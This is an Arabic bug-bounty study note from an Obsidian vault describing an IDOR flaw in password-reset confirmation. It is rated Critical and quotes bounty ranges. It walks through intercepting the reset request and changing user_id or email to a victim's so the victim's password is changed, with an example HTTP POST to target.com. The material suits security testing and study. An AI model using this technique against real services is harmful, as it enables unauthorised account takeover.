> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[03-authentication-workflow/README|🔐 المصادقة والجلسات]] / [[03-authentication-workflow/04-password-reset/README|📁 04-password-reset]]

---

# 🎯 تعديل الحساب في مسار الاستعادة (IDOR in Password Reset)

> **المرحلة**: 03.4 | **الخطورة**: Critical | **متوسط المكافأة**: $2,500 - $8,000

---

## ⚡ السيناريو القاتل
1. اطلب إعادة تعيين كلمة المرور لحسابك وحساب الضحية.
2. افتح الرابط الذي وصلك أنت.
3. عند إدخال كلمة المرور الجديدة والضغط على حفظ، اعترض الطلب:
```http
POST /api/reset-password/confirm HTTP/1.1
Host: target.com
Content-Type: application/json

{
  "token": "YOUR_VALID_TOKEN",
  "user_id": 105,
  "email": "your_email@test.com",
  "new_password": "HackedPassword123!"
}
```
4. قم بتغيير `user_id` إلى معرف الضحية (`102`) أو `email` إلى بريد الضحية.
5. إذا اعتمد السيرفر على المعرف الموجود في الـ Body بدلاً من المعرف المرتبط بالتوكن، فسيتم تغيير كلمة سر الضحية بدلاً من حسابك!
